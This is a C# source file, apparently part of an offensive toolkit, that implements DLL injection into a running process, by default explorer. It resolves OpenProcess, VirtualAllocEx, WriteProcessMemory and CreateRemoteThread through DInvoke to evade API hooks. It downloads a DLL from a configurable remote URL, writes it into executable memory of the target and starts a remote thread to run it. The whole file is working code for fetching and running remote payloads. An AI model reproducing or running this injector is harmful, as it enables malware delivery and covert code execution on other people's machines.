using System;
using System.Diagnostics;
using System.Net;
using System.Runtime.InteropServices;
using System.Text;
using System.Collections.Generic;
using System.Threading.Tasks;
using System.Net.Http;
using System.Configuration.Assemblies;
using System.Reflection;
using DInvoke.Data;
using DInvoke.ManualMap;

namespace Injection
{
    class ProgramDllInjection : IInjectionStrategy
    {

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr OpenProcessDelegate(uint processAccess, bool bInheritHandle, int processId);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr VirtualAllocExDelegate(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate bool WriteProcessMemoryDelegate(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, Int32 nSize, out IntPtr lpNumberOfBytesWritten);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr CreateRemoteThreadDelegate(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr GetProcAddressDelegate(IntPtr hModule, string procName);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr GetModuleHandleDelegate(string lpModuleName);

        public void Inject<T, U>(EncryptedPayload<T,U> encryptedPayload)
        {
            // This method is required by the IInjectionStrategy interface but is not used in this class.
        }
        private string processName = "explorer";
        public void SetProcessName(string processName)
        {
            this.processName = processName;
        }
        private string downloadUrl = null;

        public void SetDownloadUrl(string downloadUrl)
        {
            this.downloadUrl = downloadUrl;
        }
        private string payloadName = null;

        public void SetPayloadName(string payloadName)
        {
            this.payloadName = payloadName;
        }
        private string payloadType = null;

        public void SetPayloadType(string payloadType)
        {
            this.payloadType = payloadType;
        }
        private string payloadReflectionString = null;

        public void SetPayloadReflectionString(string payloadReflectionString)
        {
            this.payloadReflectionString = payloadReflectionString;
        }
        private static readonly HttpClient client = new HttpClient();

        private async Task<byte[]> download()
        {
            HttpResponseMessage response = await client.GetAsync(this.downloadUrl);
            response.EnsureSuccessStatusCode();
            return await response.Content.ReadAsByteArrayAsync();
        }

        const uint PROCESS_ALL_ACCESS = 0x001F0FFF;
        const uint MEM_COMMIT = 0x1000;
        const uint MEM_RESERVE = 0x2000;
        const uint PAGE_EXECUTE_READWRITE = 0x40;        

        private byte [] getDllBytes()
        {
            byte[] dllBytes = null;
            if (!string.IsNullOrEmpty(this.payloadName))
            {
                if (this.payloadName.Contains(":"))
                {                    
                    Console.WriteLine("Payload name contains a colon, which may indicate an absolute path: " + this.payloadName);
                    Console.WriteLine("Loading the dll directly");
                    dllBytes = Encoding.Default.GetBytes(this.payloadName + "\0");
                }
                else {
                    Console.WriteLine("Downloading DLL to local path: " + this.payloadName);
                    String dir = Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments);
                    String dllName = dir + "\\" + this.payloadName + ".dll";
                    WebClient wc = new WebClient();
                    wc.DownloadFile(this.downloadUrl, dllName);                
                    dllBytes = Encoding.Default.GetBytes(dllName+ "\0");
                }          
            }
            else {
                try
                {
                    Console.WriteLine("Downloading DLL from URL to memory: " + this.downloadUrl);
                    dllBytes = download().GetAwaiter().GetResult();
                }   
                catch (Exception ex)
                {
                    Console.WriteLine("Error downloading file: " + ex.Message);
                }
            }
            return dllBytes;
        }
        public void run()
        {

            if (string.IsNullOrEmpty(this.downloadUrl)) {
                Console.WriteLine("Error: Download URL is not set.");
                return;
            }
            
            IntPtr pOpenProcess = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "OpenProcess");
            OpenProcessDelegate OpenProcess = (OpenProcessDelegate)Marshal.GetDelegateForFunctionPointer(pOpenProcess, typeof(OpenProcessDelegate));

            IntPtr pVirtualAllocEx = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "VirtualAllocEx");
            VirtualAllocExDelegate VirtualAllocEx = (VirtualAllocExDelegate)Marshal.GetDelegateForFunctionPointer(pVirtualAllocEx, typeof(VirtualAllocExDelegate));

            IntPtr pWriteProcessMemory = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "WriteProcessMemory");
            WriteProcessMemoryDelegate WriteProcessMemory = (WriteProcessMemoryDelegate)Marshal.GetDelegateForFunctionPointer(pWriteProcessMemory, typeof(WriteProcessMemoryDelegate));

            IntPtr pCreateRemoteThread = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "CreateRemoteThread");
            CreateRemoteThreadDelegate CreateRemoteThread = (CreateRemoteThreadDelegate)Marshal.GetDelegateForFunctionPointer(pCreateRemoteThread, typeof(CreateRemoteThreadDelegate));

            IntPtr pGetProcAddress = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "GetProcAddress");
            GetProcAddressDelegate GetProcAddress = (GetProcAddressDelegate)Marshal.GetDelegateForFunctionPointer(pGetProcAddress, typeof(GetProcAddressDelegate));

            IntPtr pGetModuleHandle = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "GetModuleHandleA");
            GetModuleHandleDelegate GetModuleHandle = (GetModuleHandleDelegate)Marshal.GetDelegateForFunctionPointer(pGetModuleHandle, typeof(GetModuleHandleDelegate));

            Process[] expProc = Process.GetProcessesByName(this.processName);
            if (expProc.Length == 0)
            {
                Console.WriteLine("Error: Process not found.");
                return;
            }
            int pid = expProc[0].Id;            
            byte [] dllBytes = getDllBytes();

            if (dllBytes == null) 
            {
                Console.WriteLine("Error: DLL bytes are null.");
                return;
            }
            IntPtr hProcess = OpenProcess(0x001F0FFF, false, pid);
            IntPtr addr = VirtualAllocEx(hProcess, IntPtr.Zero, (uint)dllBytes.Length, 0x3000, 0x40);
            IntPtr outSize;
            Boolean res = WriteProcessMemory(hProcess, addr, dllBytes, dllBytes.Length, out outSize);
            if (!res)
            {
                Console.WriteLine("Error: Failed to write DLL to process memory.");
                Console.WriteLine("DLL bytes length: " + (dllBytes != null ? dllBytes.Length.ToString() : "null"));
                int errorCode = Marshal.GetLastWin32Error();
                Console.WriteLine($"WriteProcessMemory failed. Windows Error Code: {errorCode}");
                return;
            }
            if (!string.IsNullOrEmpty(this.payloadName))
            {
                Console.WriteLine("Using LoadLibraryA to inject DLL.");
                IntPtr loadLib = GetProcAddress(GetModuleHandle("kernel32.dll"), "LoadLibraryA");
                IntPtr hThread = CreateRemoteThread(hProcess, IntPtr.Zero, 0, loadLib, addr, 0, IntPtr.Zero);
            }
            else
            {
                Console.WriteLine("Using direct memory execution to inject DLL.");
                CreateRemoteThread(hProcess, IntPtr.Zero, 0, addr, IntPtr.Zero, 0, IntPtr.Zero);
            }

        }
    }
}